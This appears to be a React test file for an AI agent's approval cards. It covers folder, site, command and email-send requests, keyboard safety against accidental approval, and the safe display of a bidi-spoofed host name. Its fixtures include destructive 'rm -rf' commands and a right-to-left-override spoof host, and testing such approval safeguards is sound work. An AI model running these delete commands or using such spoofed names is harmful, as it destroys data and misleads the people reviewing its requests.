      ...approvalKindFields({
        kind: 'schedule',
        jobs: [
          { index: 1, name: 'a' },
          { index: 2, name: 'b' }
        ]
      })
    })
    const { container } = render(<PendingApprovalStack />)

    for (const box of container.querySelectorAll<HTMLButtonElement>('[data-job-index]')) {
      fireEvent.click(box)
    }

    expect(screen.getByText('Select at least one job to allow')).toBeTruthy()
    expect(container.querySelector<HTMLButtonElement>('[data-approval-run]')?.disabled).toBe(true)
    expect(container.querySelector<HTMLButtonElement>('[data-approval-deny]')?.disabled).toBe(false)
  })
})

describe('folder and site approval cards', () => {
  function setAccess(extra: Partial<ApprovalRequest> = {}) {
    $activeSessionId.set('sess-1')
    setApprovalRequest({
      choices: ['once', 'always', 'deny'],
      command: '',
      description: 'Allow read and write access to C:\\Users\\me\\docs',
      kind: 'access',
      requestId: 'sandbox-card-1',
      risk: 'The agent can change and delete files in this folder.',
      serverRequestId: 'srq-approval',
      sessionId: 'sess-1',
      target: { access: 'read_write', path: 'C:\\Users\\me\\docs' },
      ...extra
    })
  }

  function setSite(extra: Partial<ApprovalRequest> = {}) {
    $activeSessionId.set('sess-1')
    setApprovalRequest({
      choices: ['once', 'always', 'deny'],
      command: '',
      description: 'Allow the sandbox to reach example.com',
      kind: 'network',
      requestId: 'sandbox-card-2',
      risk: 'Any program in the sandbox, http and https.',
      serverRequestId: 'srq-approval',
      sessionId: 'sess-1',
      target: { host: 'example.com' },
      ...extra
    })
  }

  const reasonField = () => screen.getByRole('textbox', { name: 'Reason for denying' }) as HTMLInputElement

  it('renders a folder card: the folder, its access level, the risk line; Deny / Always allow… / Allow', async () => {
    setAccess()
    const { container } = render(<PendingApprovalStack />)

    expect(screen.getByText('Folder access')).toBeTruthy()
    expect(screen.getByText('C:\\Users\\me\\docs')).toBeTruthy()
    expect(screen.getByText(/Read and write/)).toBeTruthy()
    expect(screen.getByText('The agent can change and delete files in this folder.')).toBeTruthy()
    expect(screen.getAllByRole('button').map(button => button.textContent?.replace('↵', '').trim())).toEqual([
      'Deny',
      'Always allow…',
      'Allow'
    ])
    expect(screen.queryByText(/Command/)).toBeNull()
    expect(container.querySelector('pre')).toBeNull()
    expect(container.querySelector('[data-approval-kind="access"] .codicon-folder')).not.toBeNull()
    expect(screen.queryByRole('textbox')).toBeNull()

    fireEvent.pointerMove(screen.getByRole('button', { name: /^Allow/ }), { pointerType: 'mouse' })
    expect((await screen.findByRole('tooltip')).textContent).toContain('Until the sandbox is switched off')
  })

  it('never puts the bidirectional control characters of a site name on screen as they came', () => {
    // U+202E makes the text after it read right to left, so the name on the card would differ
    // from the host the answer is for. A card's fields come through approvalKindFields.
    setSite(approvalKindFields({ host: 'evil.example\u202Emoc.buhtig', kind: 'network' }))
    const { container } = render(<PendingApprovalStack />)
    const shown = container.querySelector('[data-slot="tool-approval-target"]')?.textContent

    expect(shown).not.toMatch(/[\u202A-\u202E\u2066-\u2069]/)
    expect(shown).toContain('evil.example\\u202emoc.buhtig')
  })

  it('offers no Allow on a folder card whose request names no folder', () => {
    // A card that names nothing to allow must not be answerable with a grant: such a request
    // is refused and never parked.
    setAccess({ risk: undefined, target: undefined })
    render(<PendingApprovalStack />)

    expect(sessionApprovalRequests('sess-1').get()).toEqual([])
    expect(screen.queryByRole('button', { name: /^Allow/ })).toBeNull()
    expect(screen.queryByRole('button', { name: 'Always allow…' })).toBeNull()
  })

  it.each([
    ['a folder', () => setAccess(approvalKindFields({ access: 'read', kind: 'access', path: '/srv/Project  Files' }))],
    ['a site', () => setSite(approvalKindFields({ host: 'example.com', kind: 'network', label: 'Web  search' }))]
  ])('draws %s with its spaces as they are, on the card and in the Always allow dialog', async (_name, park) => {
    // Ordinary text joins a run of spaces into one, and "/srv/Project  Files" would read as
    // "/srv/Project Files", which is another folder.
    park()
    const { container } = render(<PendingApprovalStack />)
    const name = /Project {2}Files|Web {2}search/

    // The white-space values that draw every space of a text.
    const keepsSpaces = /^(pre|pre-wrap|break-spaces)$/

    const drawnAsWritten = (root: ParentNode) =>
      Array.from(root.querySelectorAll('[data-slot="tool-approval-target"] *'))
        .filter(element => name.test(element.textContent ?? '') && !element.children.length)
        .map(element => keepsSpaces.test(getComputedStyle(element).whiteSpace))

    expect(drawnAsWritten(container)).toEqual([true])

    fireEvent.click(screen.getByRole('button', { name: 'Always allow…' }))

    expect(drawnAsWritten(await screen.findByRole('dialog'))).toEqual([true])
  })

  it('names a read-only folder as read only', () => {
    setAccess({ target: { access: 'read', path: 'C:\\Users\\me\\docs' } })
    render(<PendingApprovalStack />)

    expect(screen.getByText(/Read only/)).toBeTruthy()
    expect(screen.queryByText(/Read and write/)).toBeNull()
  })

  it('hides the turn activity row for a folder card and shows it for a command', () => {
    setAccess()
    const { container, unmount } = render(<PendingApprovalStack />)

    expect(container.querySelector('[data-approval-activity]')).toBeNull()
    unmount()

    setRequest('rm -rf /tmp/x', undefined, { requestId: 'apr-cmd' })
    const second = render(<PendingApprovalStack />)
    expect(second.container.querySelector('[data-approval-activity]')).not.toBeNull()
  })

  it('renders a site card: the host and the risk line', () => {
    setSite()
    const { container } = render(<PendingApprovalStack />)

    expect(screen.getByText('Website access')).toBeTruthy()
    expect(screen.getByText('example.com')).toBeTruthy()
    expect(screen.getByText('Any program in the sandbox, http and https.')).toBeTruthy()
    expect(container.querySelector('.codicon-globe')).not.toBeNull()
    expect(container.querySelector('.codicon-terminal')).toBeNull()
  })

  it('names a site by its label when the request carries one', () => {
    setSite({ target: { host: 'api.keenable.ai', label: 'Web search (api.keenable.ai)' } })
    render(<PendingApprovalStack />)

    expect(screen.getByText('Web search (api.keenable.ai)')).toBeTruthy()
  })

  it('answers Allow with {choice: "once"}', async () => {
    mockGateway()
    const respond = liveApproval()
    setSite()
    render(<PendingApprovalStack />)

    fireEvent.click(screen.getByRole('button', { name: /^Allow/ }))
    await waitFor(() => expect(respond).toHaveBeenCalledWith({ choice: 'once' }))
  })

  it('Deny opens a reason field; Enter sends the reason with {choice: "deny"}', async () => {
    mockGateway()
    const respond = liveApproval()
    setSite()
    render(<PendingApprovalStack />)

    fireEvent.click(screen.getByRole('button', { name: /^Deny$/ }))
    expect(respond).not.toHaveBeenCalled()
    const field = reasonField()
    expect(document.activeElement).toBe(field)
    expect(field.placeholder).toBe('Tell Hermes why (optional)')
    expect(field.maxLength).toBe(500)
    // While the field is open the card offers Cancel and Deny only.
    expect(screen.getAllByRole('button').map(button => button.textContent?.replace('↵', '').trim())).toEqual([
      'Cancel',
      'Deny'
    ])

    fireEvent.change(field, { target: { value: '  Not this site  ' } })
    fireEvent.submit(field.closest('form')!)

    await waitFor(() => expect(respond).toHaveBeenCalledWith({ choice: 'deny', reason: 'Not this site' }))
    await waitFor(() => expect(sessionApprovalRequests('sess-1').get()).toEqual([]))
  })

  it('sends no reason when the field is left empty', async () => {
    mockGateway()
    const respond = liveApproval()
    setAccess()
    render(<PendingApprovalStack />)

    fireEvent.click(screen.getByRole('button', { name: /^Deny$/ }))
    fireEvent.click(screen.getByRole('button', { name: /^Deny/ }))

    await waitFor(() => expect(respond).toHaveBeenCalledWith({ choice: 'deny' }))
  })

  it('Escape in the reason field cancels: nothing is sent and the card is back', async () => {
    mockGateway()
    const respond = liveApproval()
    setAccess()
    render(<PendingApprovalStack />)

    fireEvent.click(screen.getByRole('button', { name: /^Deny$/ }))
    fireEvent.change(reasonField(), { target: { value: 'draft' } })
    fireEvent.keyDown(reasonField(), { key: 'Escape' })

    expect(screen.queryByRole('textbox')).toBeNull()
    expect(screen.getByRole('button', { name: /^Allow/ })).toBeTruthy()
    await waitFor(() => expect(document.activeElement).toBe(screen.getByRole('button', { name: /^Deny$/ })))
    expect(respond).not.toHaveBeenCalled()
    expect(sessionApprovalRequests('sess-1').get()).toHaveLength(1)
  })

  it('the stack’s Escape opens the reason field, Escape closes it, Enter then denies', async () => {
    mockGateway()
    const respond = liveApproval()
    setSite()
    render(<PendingApprovalStack />)

    act(() => {
      handleApprovalKey(new KeyboardEvent('keydown', { key: 'Escape', cancelable: true }))
    })
    releaseApprovalKey()
    expect(reasonField()).toBeTruthy()
    expect(respond).not.toHaveBeenCalled()

    // Focus left the field: the stack's keys act on Cancel and Deny.
    act(() => reasonField().blur())
    act(() => {
      handleApprovalKey(new KeyboardEvent('keydown', { key: 'Escape', cancelable: true }))
    })
    releaseApprovalKey()
    expect(screen.queryByRole('textbox')).toBeNull()

    act(() => {
      handleApprovalKey(new KeyboardEvent('keydown', { key: 'Escape', cancelable: true }))
    })
    releaseApprovalKey()
    act(() => reasonField().blur())
    act(() => {
      handleApprovalKey(new KeyboardEvent('keydown', { key: 'Enter', cancelable: true }))
    })

    await waitFor(() => expect(respond).toHaveBeenCalledWith({ choice: 'deny' }))
  })

  describe('the Enter key', () => {
    /** One Enter keydown that starts on `target`, as the app's key handler sees it. */
    function pressEnterOn(target: Element) {
      const event = new KeyboardEvent('keydown', { bubbles: true, cancelable: true, key: 'Enter' })
      const listener = (keydown: Event) => handleApprovalKey(keydown as KeyboardEvent)

      target.addEventListener('keydown', listener)
      act(() => {
        fireEvent(target, event)
      })
      target.removeEventListener('keydown', listener)
      releaseApprovalKey()

      return event
    }

    const settle = () => act(() => new Promise<void>(resolve => setTimeout(resolve, 300)))

    it.each([
      ['a folder card', setAccess],
      ['a site card', setSite]
    ])('sends no answer for %s when Enter starts in an empty composer or on the page', async (_name, park) => {
      // The card can outlive its turn: an Enter meant for something else must not allow anything.
      mockGateway()
      const respond = liveApproval()
      park()

      const { container } = render(
        <>
          <PendingApprovalStack />
          <div data-slot={RICH_INPUT_SLOT} data-testid="composer" />
        </>
      )

      pressEnterOn(screen.getByTestId('composer'))
      pressEnterOn(container)
      await settle()

      expect(respond).not.toHaveBeenCalled()
      expect(sessionApprovalRequests('sess-1').get()).toHaveLength(1)
    })

    it('answers neither a folder card in front nor a command card behind it', async () => {
      mockGateway()
      const folder = liveApproval()
      const command = liveApproval('srq-command')
      setAccess()
      setApprovalRequest({
        command: 'rm -rf build',
        description: 'd',
        requestId: 'cmd',
        serverRequestId: 'srq-command',
        sessionId: 'sess-1'
      })
      const { container } = render(<PendingApprovalStack />)

      pressEnterOn(container)
      await settle()

      expect(folder).not.toHaveBeenCalled()
      expect(command).not.toHaveBeenCalled()
      expect(sessionApprovalRequests('sess-1').get()).toHaveLength(2)
    })

    it('still allows when Enter is pressed on the focused Allow button', async () => {
      mockGateway()
      const respond = liveApproval()
      setSite()
      render(<PendingApprovalStack />)
      const allow = screen.getByRole('button', { name: /^Allow/ })

      allow.focus()

      // A browser presses the focused button on Enter unless a handler took the key.
      if (!pressEnterOn(allow).defaultPrevented) {
        fireEvent.click(allow)
      }

      await waitFor(() => expect(respond).toHaveBeenCalledWith({ choice: 'once' }))
      expect(respond).toHaveBeenCalledTimes(1)
    })

    it('still denies with Escape and then Enter in the reason form', async () => {
      mockGateway()
      const respond = liveApproval()
      setAccess()
      render(<PendingApprovalStack />)

      act(() => {
        handleApprovalKey(new KeyboardEvent('keydown', { key: 'Escape', cancelable: true }))
      })
      releaseApprovalKey()

      // A browser submits the form on Enter in its text field unless a handler took the key.
      if (!pressEnterOn(reasonField()).defaultPrevented) {
        fireEvent.submit(reasonField().closest('form')!)
      }

      await waitFor(() => expect(respond).toHaveBeenCalledWith({ choice: 'deny' }))
    })
  })

  it('carries the reason on the approval.respond fallback of a restored card', async () => {
    const rpc = mockGateway()
    setAccess({ serverRequestId: undefined })
    render(<PendingApprovalStack />)

    fireEvent.click(screen.getByRole('button', { name: /^Deny$/ }))
    fireEvent.change(reasonField(), { target: { value: 'Private' } })
    fireEvent.submit(reasonField().closest('form')!)

    await waitFor(() =>
      expect(rpc).toHaveBeenCalledWith(
        'approval.respond',
        { all: false, choice: 'deny', reason: 'Private', request_id: 'sandbox-card-1', session_id: 'sess-1' },
        APPROVAL_RESPOND_REQUEST_TIMEOUT_MS,
        undefined
      )
    )
  })

  it('never offers a per-session allow, and drops Always allow… when the request does not list it', () => {
    setSite({ choices: ['once', 'session', 'always', 'deny'] })
    const { unmount } = render(<PendingApprovalStack />)

    expect(screen.queryByText(/session/i)).toBeNull()
    expect(screen.queryByRole('button', { name: /More approval options/ })).toBeNull()
    unmount()
    clearAllPrompts()

    setSite({ choices: ['once', 'deny'] })
    render(<PendingApprovalStack />)

    expect(screen.queryByRole('button', { name: 'Always allow…' })).toBeNull()
    expect(screen.getByRole('button', { name: /^Allow/ })).toBeTruthy()
  })

  it('confirms Always allow with folder copy, no command block and no config.yaml claim', async () => {
    mockGateway()
    const respond = liveApproval()
    setAccess()
    render(<PendingApprovalStack />)

    fireEvent.click(screen.getByRole('button', { name: 'Always allow…' }))

    const dialog = await screen.findByRole('dialog')
    expect(dialog.textContent).toContain('Always allow this folder?')
    expect(dialog.textContent).toContain('profile’s sandbox')
    expect(dialog.textContent).not.toMatch(/config\.yaml|command/i)
    expect(dialog.querySelector('pre')).toBeNull()
    expect(respond).not.toHaveBeenCalled()

    fireEvent.click(screen.getByRole('button', { name: 'Always allow' }))
    await waitFor(() => expect(respond).toHaveBeenCalledWith({ choice: 'always' }))
  })

  it('titles the site confirm with site copy', async () => {
    mockGateway()
    liveApproval()
    setSite()
    render(<PendingApprovalStack />)

    fireEvent.click(screen.getByRole('button', { name: 'Always allow…' }))

    const dialog = await screen.findByRole('dialog')
    expect(dialog.textContent).toContain('Always allow this site?')
    expect(dialog.textContent).toContain('allowed sites')
    expect(dialog.textContent).toContain('example.com')
  })
})

describe('connector effect on a command card', () => {
  afterEach(() => {
    cleanup()
    clearAllPrompts()
  })

  const park = (effect: Record<string, unknown>) => {
    $activeSessionId.set('sess-1')
    setApprovalRequest({
      command: '<connectors__gmail__GMAIL_SEND_EMAIL> (plugin approval rule)',
      description: 'Sending email needs your OK',
      requestId: 'effect-1',
      sessionId: 'sess-1',
      ...approvalKindFields({ effect })
    })
  }

  it('names both recipients, the account, the unread attachment and that a send cannot be undone', () => {
    park({
      account: 'work (sam@studio.example)',
      action: 'send',
      recipients: ['ana@client.example', 'ben@client.example'],
      reversible: false,
      unreadable: ['q3-report.pdf']
    })
    const { container } = render(<PendingApprovalStack />)
    const effect = container.querySelector('[data-slot="tool-approval-effect"]') as HTMLElement

    expect(effect.textContent).toContain('Sends to')
    expect(effect.textContent).toContain('ana@client.example, ben@client.example')
    expect(effect.textContent).toContain('work (sam@studio.example)')
    expect(effect.textContent).toContain('Not read by Hermes')
    expect(effect.textContent).toContain('q3-report.pdf')
    expect(effect.textContent).toContain('Can’t be undone.')
  })

  it('a draft says nothing is sent; an unknown action draws no effect', () => {
    park({ action: 'draft', recipients: ['ana@client.example'], reversible: true, unreadable: [] })
    const { container, unmount } = render(<PendingApprovalStack />)
    const effect = container.querySelector('[data-slot="tool-approval-effect"]') as HTMLElement

    expect(effect.textContent).toContain('Draft for')
    expect(effect.textContent).toContain('Nothing is sent.')
    expect(effect.textContent).not.toContain('Sends to')
    expect(effect.textContent).toContain('the signed-in account (not known until a call on this app runs)')
    unmount()
    clearAllPrompts()

    park({ action: 'publish', recipients: ['everyone'] })
    expect(render(<PendingApprovalStack />).container.querySelector('[data-slot="tool-approval-effect"]')).toBeNull()
  })
})
